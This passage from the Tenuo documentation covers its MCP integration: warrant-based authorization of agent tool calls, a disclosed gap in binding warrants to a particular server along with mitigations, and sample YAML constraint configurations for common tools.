mcp_arguments = {"path": "/var/log/app.log", "maxSize": 512 * 1024}

# 4. Extract constraints based on config
result = compiled.extract_constraints("read_file", mcp_arguments)

# 5. Authorize with PoP signature
import time

pop_sig = warrant.sign(control_key, "read_file", dict(result.constraints), int(time.time()))
authorizer = Authorizer(trusted_roots=[control_key.public_key])
authorizer.authorize_one(warrant, "read_file", dict(result.constraints), signature=bytes(pop_sig))
```

---

## Scope & Boundaries

### Tenuo Provides
- **Secure Client** (`SecureMCPClient`): Wraps the MCP SDK with warrant injection and constraint enforcement. Supports stdio, SSE, and StreamableHTTP transports.
- **Server Middleware** (`TenuoMiddleware`): Drop-in FastMCP middleware that verifies every `tools/call` and returns structured denials.
- **Server Verification** (`MCPVerifier`): Framework-agnostic warrant verification for MCP server tool handlers. Works with FastMCP, the raw MCP SDK, or any custom server.
- **Tool discovery**: Automatic wrapping of discovered tools with enforcement wrappers.
- **Warrant propagation**: Injecting warrants (+ approvals) into `params._meta` for end-to-end verification.
- **Constraint extraction**: Config-driven extraction from MCP arguments.
- **Approval gate flow**: Structured JSON-RPC errors (`-32002`) for approval-gate-protected tools with retry support.

### Tenuo Does NOT Provide
- MCP Server Framework: Use [`fastmcp`](https://github.com/jlowin/fastmcp) or the official SDK to build servers. Tenuo's `MCPVerifier` plugs into any framework.
- MCP Transport: Tenuo relies on standard transports (stdio, SSE, StreamableHTTP).
- Prompt Injection Detection: Tenuo assumes injection will happen. Instead of detecting it, Tenuo fails closed on unauthorized actions — a successful injection can still influence agent reasoning, but cannot invoke tools outside the warrant's scope.

### Server identity and destination binding

The current warrant format authorizes a tool name and its arguments. It does
not bind that authority to a particular MCP server, transport URL, or other
destination. If an agent can reach two servers that expose the same tool name,
a warrant for that name is valid at either server when both trust the same
issuer and accept the same argument constraints.

Until the protocol defines destination binding, deployments must enforce that
boundary out of band. Use one or more of these controls:

- Give tools server-qualified capability names.
- Use distinct trusted issuer sets for servers with different authority.
- Route calls through a proxy or gateway that maps each destination to its
  permitted tool names.
- Prevent an agent from selecting any destination outside the operator-approved
  routing policy, including a different trusted server.

Do not assume that the MCP transport destination is covered by Tenuo's current
warrant or proof-of-possession signature. The Agent Authorization Token draft
already defines two relevant mechanisms: the token chain's `aud` claim and the
PoP JWT's optional `aat_aud` presentation audience. Tenuo's MCP integration does
not currently populate or verify either mechanism as a destination-binding
profile.

[Issue #754](https://github.com/tenuo-ai/tenuo/issues/754) tracks the remaining
profile and implementation decisions, including destination identifier
canonicalization, which audience claim deployments require, proxy and alias
handling, compatibility, and test vectors. Changes to the AAT claim semantics
should be considered through the relevant IETF discussion so the broader
community can evaluate interoperability and security tradeoffs.

---

## Reference: Common Tool Configurations

### Filesystem

```yaml
read_file:
  constraints:
    path:
      from: body
      path: "path"
      required: true
    max_size:
      from: body
      path: "maxSize"
      type: integer
      default: 1048576

write_file:
  constraints:
    path:
      from: body
      path: "path"
      required: true
    content:
      from: body
      path: "content"
      required: true
```

### Database

```yaml
database_query:
  constraints:
    table:
      from: body
      path: "query.table"
      required: true
    operation:
      from: body
      path: "query.operation"
      required: true
      allowed_values: ["select", "insert", "update", "delete"]
    row_limit:
      from: body
      path: "query.limit"
      type: integer
      default: 100
```

### Code Execution

```yaml
execute_code:
  constraints:
    language:
      from: body
      path: "code.language"
      required: true
      allowed_values: ["python", "javascript", "bash"]
    timeout:
      from: body
      path: "code.timeout"
      type: integer
      default: 30
```

### HTTP Requests

```yaml
http_request:
  constraints:
    url:
      from: body
      path: "request.url"
      required: true
    method:
      from: body
      path: "request.method"
      required: true
      allowed_values: ["GET", "POST", "PUT", "DELETE"]
```

---

## Examples

- [`tenuo-python/examples/mcp_server.py`](https://github.com/tenuo-ai/tenuo/blob/main/tenuo-python/examples/mcp_server.py): Server patterns (middleware, raw mode, approval gates, mixed deployment)
- [`tenuo-python/examples/mcp_client.py`](https://github.com/tenuo-ai/tenuo/blob/main/tenuo-python/examples/mcp_client.py): Multi-transport client patterns
- [`tenuo-python/examples/mcp/`](https://github.com/tenuo-ai/tenuo/tree/main/tenuo-python/examples/mcp): LangChain, CrewAI, A2A, delegation demos

---

## See Also

- [API Reference → MCP Integration](./api-reference#mcp-integration)
- [Argument Extraction](./constraints#argument-extraction)
- [Constraints Guide](./constraints)
- [Security Best Practices](./security)
- [Wire Format Specification](./spec/wire-format-v1)
